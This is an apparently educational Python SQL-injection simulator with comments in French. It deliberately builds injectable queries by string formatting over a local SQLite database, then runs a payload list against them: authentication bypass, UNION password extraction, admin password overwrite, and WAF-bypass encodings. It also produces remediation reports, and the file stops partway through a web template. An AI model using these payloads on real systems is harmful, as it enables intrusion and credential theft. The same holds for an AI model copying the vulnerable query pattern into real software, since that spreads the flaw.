#!/usr/bin/env python3
"""
🎯 Simulateur d'Attaques SQL - Projet 13
Outil éducatif pour tester les vulnérabilités SQL injection
"""

import sqlite3
import re
import json
import time
import logging
import argparse
import sys
import os
from typing import Dict, List, Tuple, Optional, Any
from dataclasses import dataclass, asdict
from datetime import datetime
from pathlib import Path
import threading

import requests
from flask import Flask, render_template_string, request, jsonify, session, redirect, url_for
from colorama import init, Fore, Style
from tabulate import tabulate
from tqdm import tqdm

# Initialisation colorama
init(autoreset=True)

# Configuration du logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('sql_injection_simulator.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

@dataclass
class SQLInjectionTest:
    """Représente un test d'injection SQL"""
    test_id: str
    name: str
    description: str
    payload: str
    category: str
    difficulty: str
    expected_behavior: str
    is_malicious: bool = True

@dataclass
class VulnerableQuery:
    """Représente une requête vulnérable"""
    query_id: str
    name: str
    sql_template: str
    description: str
    vulnerability_type: str
    parameters: List[str]
    example_safe: str
    example_malicious: str

@dataclass
class TestResult:
    """Résultat d'un test d'injection"""
    test_id: str
    query_id: str
    payload: str
    success: bool
    execution_time: float
    error_message: str
    data_returned: List[Dict]
    vulnerability_detected: bool
    risk_level: str
    timestamp: datetime

@dataclass
class SimulationReport:
    """Rapport de simulation complète"""
    session_id: str
    total_tests: int
    successful_injections: int
    failed_attempts: int
    vulnerabilities_found: int
    risk_score: float
    test_results: List[TestResult]
    recommendations: List[str]
    timestamp: datetime
    duration: float

class SQLInjectionSimulator:
    """Simulateur principal pour les attaques SQL injection"""
    
    def __init__(self, db_path: str = "vulnerable_app.db"):
        self.db_path = db_path
        self.session_id = f"sim_{int(time.time())}"
        self.app = None
        
        # Initialiser la base de données
        self.init_database()
        
        # Charger les tests d'injection
        self.injection_tests = self.load_injection_tests()
        
        # Charger les requêtes vulnérables
        self.vulnerable_queries = self.load_vulnerable_queries()
        
        # Thread lock pour thread safety
        self.lock = threading.Lock()
        
        # Résultats de simulation
        self.test_results = []
    
    def init_database(self):
        """Initialiser la base de données test vulnérable"""
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        # Table des utilisateurs (vulnérable)
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS users (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT NOT NULL,
                password TEXT NOT NULL,
                email TEXT,
                role TEXT DEFAULT 'user',
                active INTEGER DEFAULT 1,
                created_at TEXT DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        
        # Table des produits
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS products (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT NOT NULL,
                price REAL,
                description TEXT,
                category TEXT,
                stock INTEGER DEFAULT 0,
                created_at TEXT DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        
        # Table des commandes
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS orders (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                product_id INTEGER,
                quantity INTEGER,
                total_price REAL,
                order_date TEXT DEFAULT CURRENT_TIMESTAMP,
                status TEXT DEFAULT 'pending',
                FOREIGN KEY (user_id) REFERENCES users (id),
                FOREIGN KEY (product_id) REFERENCES products (id)
            )
        ''')
        
        # Table des logs de tests
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS test_logs (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_id TEXT NOT NULL,
                test_id TEXT,
                query_id TEXT,
                payload TEXT,
                success INTEGER,
                execution_time REAL,
                error_message TEXT,
                vulnerability_detected INTEGER,
                risk_level TEXT,
                timestamp TEXT DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        
        # Insérer des données test si la table est vide
        cursor.execute('SELECT COUNT(*) FROM users')
        if cursor.fetchone()[0] == 0:
            # Utilisateurs de test
            test_users = [
                ('admin', 'admin123', 'admin@test.com', 'admin'),
                ('user1', 'password', 'user1@test.com', 'user'),
                ('john_doe', 'john123', 'john@example.com', 'user'),
                ('alice_smith', 'alice456', 'alice@example.com', 'manager'),
                ('bob_wilson', 'bob789', 'bob@example.com', 'user'),
                ('test_user', 'test', 'test@test.com', 'user')
            ]
            
            for username, password, email, role in test_users:
                cursor.execute('''
                    INSERT INTO users (username, password, email, role)
                    VALUES (?, ?, ?, ?)
                ''', (username, password, email, role))
            
            # Produits de test
            test_products = [
                ('Laptop Dell', 999.99, 'Ordinateur portable Dell XPS', 'Electronics', 10),
                ('iPhone 15', 1200.00, 'Smartphone Apple dernier modèle', 'Electronics', 5),
                ('Livre Python', 45.50, 'Guide complet Python', 'Books', 20),
                ('Chaise Bureau', 299.99, 'Chaise ergonomique', 'Furniture', 15),
                ('Casque Audio', 199.99, 'Casque sans fil premium', 'Electronics', 8)
            ]
            
            for name, price, description, category, stock in test_products:
                cursor.execute('''
                    INSERT INTO products (name, price, description, category, stock)
                    VALUES (?, ?, ?, ?, ?)
                ''', (name, price, description, category, stock))
            
            # Commandes de test
            cursor.execute('''
                INSERT INTO orders (user_id, product_id, quantity, total_price)
                VALUES (1, 1, 1, 999.99), (2, 3, 2, 91.00), (3, 2, 1, 1200.00)
            ''')
        
        conn.commit()
        conn.close()
        logger.info("Base de données vulnérable initialisée")
    
    def load_injection_tests(self) -> List[SQLInjectionTest]:
        """Charger les tests d'injection SQL prédéfinis"""
        tests = [
            # Tests basiques
            SQLInjectionTest(
                test_id="basic_001",
                name="Injection OR basique",
                description="Test d'injection avec OR 1=1 pour bypasser l'authentification",
                payload="' OR '1'='1",
                category="Authentication Bypass",
                difficulty="Débutant",
                expected_behavior="Retourne tous les utilisateurs"
            ),
            
            SQLInjectionTest(
                test_id="basic_002",
                name="Injection Union basique",
                description="Test d'injection UNION pour extraire des données",
                payload="' UNION SELECT username, password, email, role, active, created_at, id FROM users--",
                category="Data Extraction",
                difficulty="Débutant",
                expected_behavior="Expose les mots de passe des utilisateurs"
            ),
            
            SQLInjectionTest(
                test_id="basic_003",
                name="Injection commentaire",
                description="Test avec commentaires SQL pour ignorer la suite",
                payload="admin'--",
                category="Authentication Bypass",
                difficulty="Débutant",
                expected_behavior="Connexion en tant qu'admin sans mot de passe"
            ),
            
            # Tests intermédiaires
            SQLInjectionTest(
                test_id="inter_001",
                name="Injection Time-based blind",
                description="Test d'injection aveugle basée sur le temps",
                payload="' AND (SELECT COUNT(*) FROM sqlite_master) > 0--",
                category="Blind SQL Injection",
                difficulty="Intermédiaire",
                expected_behavior="Détection basée sur le temps de réponse"
            ),
            
            SQLInjectionTest(
                test_id="inter_002",
                name="Injection Boolean-based blind",
                description="Test d'injection aveugle basée sur les booléens",
                payload="' AND (SELECT COUNT(*) FROM users) > 0--",
                category="Blind SQL Injection",
                difficulty="Intermédiaire",
                expected_behavior="Révèle l'existence de la table users"
            ),
            
            SQLInjectionTest(
                test_id="inter_003",
                name="Injection avec subquery",
                description="Test d'injection utilisant des sous-requêtes",
                payload="' AND (SELECT username FROM users WHERE id=1)='admin'--",
                category="Data Enumeration",
                difficulty="Intermédiaire",
                expected_behavior="Confirme que l'admin a l'ID 1"
            ),
            
            # Tests avancés
            SQLInjectionTest(
                test_id="adv_001",
                name="Injection Error-based",
                description="Test d'injection basée sur les erreurs SQL",
                payload="' AND (SELECT * FROM (SELECT COUNT(*), CONCAT(version(), FLOOR(RAND(0)*2)) x FROM information_schema.tables GROUP BY x) a)--",
                category="Error-based Injection",
                difficulty="Avancé",
                expected_behavior="Révèle la version de la base de données via erreur"
            ),
            
            SQLInjectionTest(
                test_id="adv_002",
                name="Injection Second-order",
                description="Test d'injection de second ordre",
                payload="admin'; UPDATE users SET password='hacked' WHERE username='admin'--",
                category="Second-order Injection",
                difficulty="Avancé",
                expected_behavior="Modifie le mot de passe admin lors d'une requête suivante"
            ),
            
            SQLInjectionTest(
                test_id="adv_003",
                name="Injection avec bypass de WAF",
                description="Test d'injection avec techniques de contournement",
                payload="/*!50000%55nion*/ /*!50000%53elect*/ username,password /*!50000%66rom*/ users--",
                category="WAF Bypass",
                difficulty="Avancé",
                expected_behavior="Contourne les protections basiques et extrait les données"
            )
        ]
        
        logger.info(f"{len(tests)} tests d'injection chargés")
        return tests
    
    def load_vulnerable_queries(self) -> List[VulnerableQuery]:
        """Charger les requêtes vulnérables pour les tests"""
        queries = [
            VulnerableQuery(
                query_id="login_001",
                name="Authentification utilisateur",
                sql_template="SELECT * FROM users WHERE username = '{}' AND password = '{}'",
                description="Requête de connexion vulnérable (concaténation directe)",
                vulnerability_type="String Injection",
                parameters=["username", "password"],
                example_safe="admin, admin123",
                example_malicious="admin, ' OR '1'='1"
            ),
            
            VulnerableQuery(
                query_id="search_001",
                name="Recherche de produits",
                sql_template="SELECT * FROM products WHERE name LIKE '%{}%'",
                description="Recherche de produits avec LIKE vulnérable",
                vulnerability_type="String Injection",
                parameters=["search_term"],
                example_safe="laptop",
                example_malicious="' UNION SELECT id,username,password,email,role,active,created_at FROM users--"
            ),
            
            VulnerableQuery(
                query_id="order_001",
                name="Détails de commande",
                sql_template="SELECT * FROM orders WHERE user_id = {} AND id = {}",
                description="Récupération de commande sans paramètres liés",
                vulnerability_type="Numeric Injection",
                parameters=["user_id", "order_id"],
                example_safe="1, 1",
                example_malicious="1 UNION SELECT id,username,password,email,role,active FROM users, 1"
            ),
            
            VulnerableQuery(
                query_id="update_001",
                name="Mise à jour profil",
                sql_template="UPDATE users SET email = '{}' WHERE id = {}",
                description="Mise à jour d'email sans validation",
                vulnerability_type="Update Injection",
                parameters=["new_email", "user_id"],
                example_safe="newemail@test.com, 1",
                example_malicious="hacker@evil.com', password='pwned' WHERE username='admin';--"
            )
        ]
        
        logger.info(f"{len(queries)} requêtes vulnérables chargées")
        return queries
    
    def execute_vulnerable_query(self, query: VulnerableQuery, parameters: List[str]) -> Tuple[bool, List[Dict], str, float]:
        """Exécuter une requête vulnérable avec les paramètres donnés"""
        start_time = time.time()
        
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            # Construire la requête vulnérable (sans paramètres liés)
            sql_query = query.sql_template.format(*parameters)
            logger.debug(f"Exécution de la requête: {sql_query}")
            
            # Exécuter la requête
            cursor.execute(sql_query)
            
            # Récupérer les résultats selon le type de requête
            if sql_query.strip().upper().startswith(('SELECT', 'WITH')):
                results = cursor.fetchall()
                columns = [desc[0] for desc in cursor.description]
                
                # Convertir en liste de dictionnaires
                data = []
                for row in results:
                    data.append(dict(zip(columns, row)))
            else:
                # Pour UPDATE, INSERT, DELETE
                conn.commit()
                data = [{"affected_rows": cursor.rowcount}]
            
            conn.close()
            execution_time = time.time() - start_time
            
            return True, data, "", execution_time
            
        except Exception as e:
            execution_time = time.time() - start_time
            error_msg = str(e)
            logger.error(f"Erreur lors de l'exécution de la requête: {error_msg}")
            return False, [], error_msg, execution_time
    
    def test_injection(self, test: SQLInjectionTest, query: VulnerableQuery) -> TestResult:
        """Tester une injection SQL sur une requête vulnérable"""
        
        # Préparer les paramètres avec la payload d'injection
        if query.query_id == "login_001":
            parameters = ["admin", test.payload]
        elif query.query_id == "search_001":
            parameters = [test.payload]
        elif query.query_id == "order_001":
            parameters = ["1", test.payload]
        elif query.query_id == "update_001":
            parameters = [test.payload, "1"]
        else:
            parameters = [test.payload]
        
        # Exécuter la requête
        success, data, error_message, execution_time = self.execute_vulnerable_query(query, parameters)
        
        # Analyser le résultat pour détecter la vulnérabilité
        vulnerability_detected = self.analyze_injection_result(test, query, data, error_message)
        
        # Calculer le niveau de risque
        risk_level = self.calculate_risk_level(test, vulnerability_detected, data)
        
        # Créer le résultat
        result = TestResult(
            test_id=test.test_id,
            query_id=query.query_id,
            payload=test.payload,
            success=success,
            execution_time=execution_time,
            error_message=error_message,
            data_returned=data,
            vulnerability_detected=vulnerability_detected,
            risk_level=risk_level,
            timestamp=datetime.now()
        )
        
        # Enregistrer dans les logs
        self.log_test_result(result)
        
        return result
    
    def analyze_injection_result(self, test: SQLInjectionTest, query: VulnerableQuery, 
                                data: List[Dict], error_message: str) -> bool:
        """Analyser le résultat pour détecter si l'injection a réussi"""
        
        # Critères de détection selon le type de test
        if test.category == "Authentication Bypass":
            # Si on récupère plusieurs utilisateurs avec un bypass
            return len(data) > 1 or (len(data) == 1 and data[0].get('username') == 'admin')
            
        elif test.category == "Data Extraction":
            # Si on récupère des colonnes non attendues ou plus de données
            if data and isinstance(data[0], dict):
                expected_columns = ['id', 'name', 'price', 'description', 'category', 'stock']
                actual_columns = list(data[0].keys())
                # Détecte si des colonnes inattendues apparaissent
                unexpected_columns = set(actual_columns) - set(expected_columns)
                return len(unexpected_columns) > 0 or len(data) > 10
                
        elif test.category == "Blind SQL Injection":
            # Injection aveugle - détecte via le temps d'exécution ou erreurs spécifiques
            return "syntax error" not in error_message.lower() and len(data) >= 0
            
        elif test.category == "Error-based Injection":
            # Détecte les erreurs qui révèlent des informations
            error_keywords = ['version', 'database', 'table', 'column', 'syntax']
            return any(keyword in error_message.lower() for keyword in error_keywords)
            
        elif test.category in ["Second-order Injection", "Update Injection"]:
            # Détecte les modifications non autorisées
            return not error_message and len(data) > 0
            
        # Par défaut, considère comme vulnérable si on récupère des données
        return len(data) > 0 and not error_message
    
    def calculate_risk_level(self, test: SQLInjectionTest, vulnerability_detected: bool, 
                           data: List[Dict]) -> str:
        """Calculer le niveau de risque d'une vulnérabilité détectée"""
        if not vulnerability_detected:
            return "SAFE"
        
        # Scoring basé sur la catégorie et l'impact
        risk_score = 0
        
        # Score de base selon la catégorie
        category_scores = {
            "Authentication Bypass": 25,
            "Data Extraction": 20,
            "Blind SQL Injection": 15,
            "Error-based Injection": 18,
            "Second-order Injection": 22,
            "WAF Bypass": 20,
            "Update Injection": 30
        }
        
        risk_score += category_scores.get(test.category, 10)
        
        # Score selon la difficulté
        difficulty_scores = {
            "Débutant": 10,
            "Intermédiaire": 20,
            "Avancé": 30
        }
        
        risk_score += difficulty_scores.get(test.difficulty, 10)
        
        # Score selon la quantité de données exposées
        if len(data) > 10:
            risk_score += 20
        elif len(data) > 5:
            risk_score += 10
        elif len(data) > 0:
            risk_score += 5
        
        # Score si des données sensibles sont exposées
        sensitive_keywords = ['password', 'email', 'admin', 'role']
        if data and any(any(keyword in str(v).lower() for keyword in sensitive_keywords) 
                       for row in data for v in row.values() if isinstance(v, str)):
            risk_score += 25
        
        # Déterminer le niveau de risque
        if risk_score >= 70:
            return "CRITICAL"
        elif risk_score >= 50:
            return "HIGH"
        elif risk_score >= 30:
            return "MEDIUM"
        elif risk_score >= 10:
            return "LOW"
        else:
            return "SAFE"
    
    def log_test_result(self, result: TestResult):
        """Enregistrer le résultat de test dans la base de données"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT INTO test_logs 
                (session_id, test_id, query_id, payload, success, execution_time, 
                 error_message, vulnerability_detected, risk_level, timestamp)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            ''', (
                self.session_id,
                result.test_id,
                result.query_id,
                result.payload,
                1 if result.success else 0,
                result.execution_time,
                result.error_message,
                1 if result.vulnerability_detected else 0,
                result.risk_level,
                result.timestamp.isoformat()
            ))
            
            conn.commit()
            conn.close()
            
        except Exception as e:
            logger.error(f"Erreur lors de l'enregistrement du résultat: {e}")
    
    def run_simulation(self, test_categories: List[str] = None, 
                      query_ids: List[str] = None) -> SimulationReport:
        """Lancer une simulation complète d'attaques SQL"""
        start_time = time.time()
        logger.info(f"Démarrage de la simulation {self.session_id}")
        
        # Filtrer les tests selon les catégories demandées
        tests_to_run = self.injection_tests
        if test_categories:
            tests_to_run = [t for t in tests_to_run if t.category in test_categories]
        
        # Filtrer les requêtes selon les IDs demandés
        queries_to_test = self.vulnerable_queries
        if query_ids:
            queries_to_test = [q for q in queries_to_test if q.query_id in query_ids]
        
        total_tests = len(tests_to_run) * len(queries_to_test)
        successful_injections = 0
        failed_attempts = 0
        vulnerabilities_found = 0
        test_results = []
        
        print(f"\n{Fore.CYAN}🎯 SIMULATION D'ATTAQUES SQL{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*80}{Style.RESET_ALL}")
        print(f"Session: {self.session_id}")
        print(f"Tests à exécuter: {total_tests}")
        print(f"Requêtes cibles: {len(queries_to_test)}")
        print(f"Types d'attaques: {len(tests_to_run)}")
        
        # Barre de progression
        with tqdm(total=total_tests, desc="Exécution des tests", unit="test") as pbar:
            for query in queries_to_test:
                for test in tests_to_run:
                    pbar.set_description(f"Test {test.name} sur {query.name}")
                    
                    result = self.test_injection(test, query)
                    test_results.append(result)
                    
                    if result.success:
                        successful_injections += 1
                        if result.vulnerability_detected:
                            vulnerabilities_found += 1
                    else:
                        failed_attempts += 1
                    
                    pbar.update(1)
                    time.sleep(0.1)  # Petite pause pour éviter la surcharge
        
        # Calculer le score de risque global
        risk_scores = {"CRITICAL": 4, "HIGH": 3, "MEDIUM": 2, "LOW": 1, "SAFE": 0}
        total_risk_score = sum(risk_scores.get(r.risk_level, 0) for r in test_results)
        max_possible_score = len(test_results) * 4
        risk_score = (total_risk_score / max_possible_score * 100) if max_possible_score > 0 else 0
        
        # Générer des recommandations
        recommendations = self.generate_recommendations(test_results)
        
        # Créer le rapport
        simulation_duration = time.time() - start_time
        report = SimulationReport(
            session_id=self.session_id,
            total_tests=total_tests,
            successful_injections=successful_injections,
            failed_attempts=failed_attempts,
            vulnerabilities_found=vulnerabilities_found,
            risk_score=risk_score,
            test_results=test_results,
            recommendations=recommendations,
            timestamp=datetime.now(),
            duration=simulation_duration
        )
        
        self.test_results = test_results
        logger.info(f"Simulation terminée en {simulation_duration:.2f}s")
        
        return report
    
    def generate_recommendations(self, results: List[TestResult]) -> List[str]:
        """Générer des recommandations de sécurité basées sur les résultats"""
        recommendations = []
        
        # Analyser les vulnérabilités trouvées
        vulnerable_queries = set()
        critical_vulns = 0
        high_vulns = 0
        categories_found = set()
        
        for result in results:
            if result.vulnerability_detected:
                vulnerable_queries.add(result.query_id)
                categories_found.add(self.get_test_by_id(result.test_id).category)
                
                if result.risk_level == "CRITICAL":
                    critical_vulns += 1
                elif result.risk_level == "HIGH":
                    high_vulns += 1
        
        # Recommandations générales
        if len(vulnerable_queries) > 0:
            recommendations.append(f"🚨 {len(vulnerable_queries)} requête(s) vulnérable(s) détectée(s) - Action immédiate requise")
        
        if critical_vulns > 0:
            recommendations.append(f"🔴 {critical_vulns} vulnérabilité(s) critique(s) - Risque très élevé de compromission")
        
        if high_vulns > 0:
            recommendations.append(f"🟠 {high_vulns} vulnérabilité(s) haute(s) - Correction prioritaire recommandée")
        
        # Recommandations par catégorie
        if "Authentication Bypass" in categories_found:
            recommendations.append("🔐 Utiliser des requêtes préparées pour l'authentification")
            recommendations.append("🛡️ Implémenter une validation stricte des entrées utilisateur")
        
        if "Data Extraction" in categories_found:
            recommendations.append("📊 Limiter les permissions de la base de données")
            recommendations.append("🔒 Chiffrer les données sensibles dans la base")
        
        if any("Injection" in cat for cat in categories_found):
            recommendations.append("⚡ Remplacer TOUTES les concaténations SQL par des requêtes préparées")
            recommendations.append("🚫 Implémenter un WAF (Web Application Firewall)")
        
        # Recommandations techniques spécifiques
        recommendations.extend([
            "🔧 Utiliser des ORM sécurisés (SQLAlchemy, Django ORM)",
            "🏷️ Valider et assainir toutes les entrées utilisateur",
            "👥 Appliquer le principe des moindres privilèges pour les comptes DB",
            "📝 Activer le logging des requêtes SQL pour monitoring",
            "🔍 Effectuer des audits de sécurité réguliers",
            "🎯 Former les développeurs aux bonnes pratiques SQL sécurisées"
        ])
        
        return recommendations
    
    def get_test_by_id(self, test_id: str) -> SQLInjectionTest:
        """Récupérer un test par son ID"""
        for test in self.injection_tests:
            if test.test_id == test_id:
                return test
        return None
    
    def display_results(self, report: SimulationReport, detailed: bool = False):
        """Afficher les résultats de la simulation"""
        
        # Couleurs selon le niveau de risque
        colors = {
            'SAFE': Fore.GREEN,
            'LOW': Fore.YELLOW,
            'MEDIUM': Fore.YELLOW,
            'HIGH': Fore.RED,
            'CRITICAL': Fore.RED + Style.BRIGHT
        }
        
        print(f"\n{Fore.CYAN}📊 RAPPORT DE SIMULATION{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*80}{Style.RESET_ALL}")
        
        print(f"🆔 Session: {report.session_id}")
        print(f"📅 Date: {report.timestamp.strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"⏱️  Durée: {report.duration:.2f} secondes")
        print(f"📋 Tests exécutés: {report.total_tests}")
        print(f"✅ Injections réussies: {report.successful_injections}")
        print(f"❌ Tentatives échouées: {report.failed_attempts}")
        print(f"🚨 Vulnérabilités trouvées: {report.vulnerabilities_found}")
        print(f"📈 Score de risque global: {report.risk_score:.1f}/100")
        
        if detailed and report.test_results:
            print(f"\n{Fore.CYAN}🔍 DÉTAILS DES TESTS{Style.RESET_ALL}")
            
            # Grouper par requête
            results_by_query = {}
            for result in report.test_results:
                if result.query_id not in results_by_query:
                    results_by_query[result.query_id] = []
                results_by_query[result.query_id].append(result)
            
            for query_id, results in results_by_query.items():
                query = next((q for q in self.vulnerable_queries if q.query_id == query_id), None)
                if query:
                    print(f"\n🎯 {query.name} ({query_id})")
                    print(f"   📝 {query.description}")
                    
                    vuln_results = [r for r in results if r.vulnerability_detected]
                    if vuln_results:
                        print(f"   ⚠️  {len(vuln_results)} vulnérabilité(s) détectée(s)")
                        
                        for result in vuln_results:
                            test = self.get_test_by_id(result.test_id)
                            color = colors.get(result.risk_level, Fore.WHITE)
                            print(f"      • {color}{test.name} - {result.risk_level}{Style.RESET_ALL}")
                            print(f"        Payload: {result.payload}")
                            print(f"        Données exposées: {len(result.data_returned)} enregistrement(s)")
                    else:
                        print(f"   ✅ Aucune vulnérabilité détectée")
        
        # Afficher les recommandations
        if report.recommendations:
            print(f"\n{Fore.GREEN}💡 RECOMMANDATIONS DE SÉCURITÉ{Style.RESET_ALL}")
            for i, rec in enumerate(report.recommendations, 1):
                print(f"  {i}. {rec}")
    
    def generate_report(self, report: SimulationReport, format: str = 'json') -> str:
        """Générer un rapport dans le format demandé"""
        if format == 'json':
            return json.dumps(asdict(report), indent=2, default=str)
        elif format == 'html':
            return self.generate_html_report(report)
        else:
            return str(asdict(report))
    
    def generate_html_report(self, report: SimulationReport) -> str:
        """Générer un rapport HTML détaillé"""
        
        # Statistiques par niveau de risque
        risk_stats = {"SAFE": 0, "LOW": 0, "MEDIUM": 0, "HIGH": 0, "CRITICAL": 0}
        for result in report.test_results:
            risk_stats[result.risk_level] += 1
        
        html = f"""
        <!DOCTYPE html>
        <html>
        <head>
            <title>Rapport Simulation SQL Injection - {report.session_id}</title>
            <style>
                body {{ font-family: Arial, sans-serif; margin: 20px; background-color: #f5f5f5; }}
                .header {{ background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 30px; text-align: center; border-radius: 10px; }}
                .stats {{ display: flex; justify-content: space-around; margin: 30px 0; }}
                .stat-box {{ background: white; padding: 25px; border-radius: 10px; text-align: center; box-shadow: 0 4px 6px rgba(0,0,0,0.1); min-width: 120px; }}
                .stat-number {{ font-size: 2.5em; font-weight: bold; color: #667eea; }}
                .results {{ margin: 20px 0; }}
                .test-result {{ background: white; margin: 10px 0; padding: 20px; border-radius: 10px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }}
                .test-header {{ display: flex; justify-content: space-between; align-items: center; }}
                .risk-critical {{ border-left: 5px solid #dc3545; }}
                .risk-high {{ border-left: 5px solid #fd7e14; }}
                .risk-medium {{ border-left: 5px solid #ffc107; }}
                .risk-low {{ border-left: 5px solid #28a745; }}
                .risk-safe {{ border-left: 5px solid #6c757d; }}
                .risk-badge {{ padding: 5px 15px; border-radius: 20px; color: white; font-weight: bold; }}
                .risk-critical-bg {{ background-color: #dc3545; }}
                .risk-high-bg {{ background-color: #fd7e14; }}
                .risk-medium-bg {{ background-color: #ffc107; color: black; }}
                .risk-low-bg {{ background-color: #28a745; }}
                .risk-safe-bg {{ background-color: #6c757d; }}
                .payload {{ font-family: monospace; background: #f8f9fa; padding: 10px; border-radius: 5px; margin: 10px 0; }}
                .recommendations {{ background: white; padding: 25px; border-radius: 10px; margin: 20px 0; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }}
                .recommendation {{ background: #d1ecf1; padding: 15px; margin: 10px 0; border-radius: 8px; border-left: 4px solid #17a2b8; }}
                table {{ width: 100%; border-collapse: collapse; background: white; border-radius: 10px; overflow: hidden; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }}
                th, td {{ padding: 12px; text-align: left; border-bottom: 1px solid #dee2e6; }}
                th {{ background-color: #495057; color: white; }}
                .footer {{ text-align: center; margin: 30px 0; color: #6c757d; }}
            </style>
        </head>
        <body>
            <div class="header">
                <h1>🎯 Rapport de Simulation SQL Injection</h1>
                <p><strong>Session:</strong> {report.session_id}</p>
                <p><strong>Date:</strong> {report.timestamp.strftime('%Y-%m-%d %H:%M:%S')}</p>
                <p><strong>Durée:</strong> {report.duration:.2f} secondes</p>
            </div>
            
            <div class="stats">
                <div class="stat-box">
                    <div class="stat-number">{report.total_tests}</div>
                    <div>Tests Exécutés</div>
                </div>
                <div class="stat-box">
                    <div class="stat-number">{report.vulnerabilities_found}</div>
                    <div>Vulnérabilités</div>
                </div>
                <div class="stat-box">
                    <div class="stat-number">{report.successful_injections}</div>
                    <div>Injections Réussies</div>
                </div>
                <div class="stat-box">
                    <div class="stat-number">{report.risk_score:.0f}%</div>
                    <div>Score Risque</div>
                </div>
            </div>
            
            <h2>📊 Répartition par Niveau de Risque</h2>
            <table>
                <tr><th>Niveau</th><th>Nombre</th><th>Pourcentage</th></tr>
        """
        
        for level, count in risk_stats.items():
            percentage = (count / len(report.test_results) * 100) if report.test_results else 0
            html += f"<tr><td>{level}</td><td>{count}</td><td>{percentage:.1f}%</td></tr>"
        
        html += "</table>"
        
        # Résultats détaillés des vulnérabilités
        vulnerable_results = [r for r in report.test_results if r.vulnerability_detected]
        if vulnerable_results:
            html += '<h2>🚨 Vulnérabilités Détectées</h2><div class="results">'
            
            for result in vulnerable_results:
                test = self.get_test_by_id(result.test_id)
                risk_class = f"risk-{result.risk_level.lower()}"
                risk_badge_class = f"risk-{result.risk_level.lower()}-bg"
                
                html += f'''
                <div class="test-result {risk_class}">
                    <div class="test-header">
                        <h3>{test.name if test else result.test_id}</h3>
                        <span class="risk-badge {risk_badge_class}">{result.risk_level}</span>
                    </div>
                    <p><strong>Requête cible:</strong> {result.query_id}</p>
                    <p><strong>Description:</strong> {test.description if test else "Non disponible"}</p>
                    <p><strong>Catégorie:</strong> {test.category if test else "Unknown"}</p>
                    <div class="payload"><strong>Payload:</strong> {result.payload}</div>
                    <p><strong>Données exposées:</strong> {len(result.data_returned)} enregistrement(s)</p>
                    <p><strong>Temps d'exécution:</strong> {result.execution_time:.3f}s</p>
                </div>
                '''
            
            html += '</div>'
        
        # Recommandations
        if report.recommendations:
            html += '<div class="recommendations"><h2>💡 Recommandations de Sécurité</h2>'
            for i, rec in enumerate(report.recommendations, 1):
                html += f'<div class="recommendation">{i}. {rec}</div>'
            html += '</div>'
        
        html += '''
            <div class="footer">
                <p>Rapport généré par le Simulateur d'Attaques SQL - Projet 13</p>
                <p>Outil éducatif pour la sensibilisation à la sécurité des bases de données</p>
            </div>
        </body>
        </html>
        '''
        
        return html
    
    def create_web_interface(self):
        """Créer l'interface web Flask"""
        app = Flask(__name__)
        app.secret_key = "sql_injection_simulator_secret_key_2025"
        
        @app.route('/')
        def index():
            return render_template_string('''
            <!DOCTYPE html>
            <html>
            <head>
                <title>Simulateur d'Attaques SQL</title>
                <style>
                    body { font-family: Arial, sans-serif; margin: 20px; background: #f5f5f5; }
                    .container { max-width: 1200px; margin: 0 auto; background: white; padding: 20px; border-radius: 10px; }
                    .header { background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 20px; text-align: center; border-radius: 10px; margin-bottom: 20px; }
                    .section { margin: 20px 0; padding: 20px; border: 1px solid #ddd; border-radius: 10px; background: #f9f9f9; }
                    .form-group { margin: 15px 0; }
                    label { display: block; margin-bottom: 5px; font-weight: bold; }
                    input[type="text"], select, textarea { width: 100%; padding: 10px; margin: 5px 0; border: 1px solid #ddd; border-radius: 5px; }
                    button { padding: 10px 20px; margin: 10px; background: #667eea; color: white; border: none; border-radius: 5px; cursor: pointer; }
                    button:hover { background: #764ba2; }
                    .result { margin: 20px 0; padding: 20px; border: 1px solid #ddd; border-radius: 10px; }
                    .progress { display: none; text-align: center; padding: 20px; }
                    .vulnerability { background: #f8d7da; padding: 15px; margin: 10px 0; border-radius: 5px; border-left: 4px solid #dc3545; }
                    .safe { background: #d4edda; padding: 15px; margin: 10px 0; border-radius: 5px; border-left: 4px solid #28a745; }
                    .payload { font-family: monospace; background: #e9ecef; padding: 10px; border-radius: 5px; margin: 10px 0; }
                    .stats { display: flex; gap: 20px; margin: 20px 0; }
                    .stat-box { background: #f8f9fa; padding: 15px; border-radius: 5px; text-align: center; flex: 1; }
                    .spinner { border: 4px solid #f3f3f3; border-top: 4px solid #667eea; border-radius: 50%; width: 40px; height: 40px; animation: spin 2s linear infinite; margin: 20px auto; }
                    @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
                    .tabs { display: flex; background: #f8f9fa; border-radius: 10px; margin-bottom: 20px; }
                    .tab { flex: 1; padding: 15px; text-align: center; cursor: pointer; border-radius: 10px; }
                    .tab.active { background: #667eea; color: white; }
                    .tab-content { display: none; }
                    .tab-content.active { display: block; }
                </style>
            </head>
            <body>
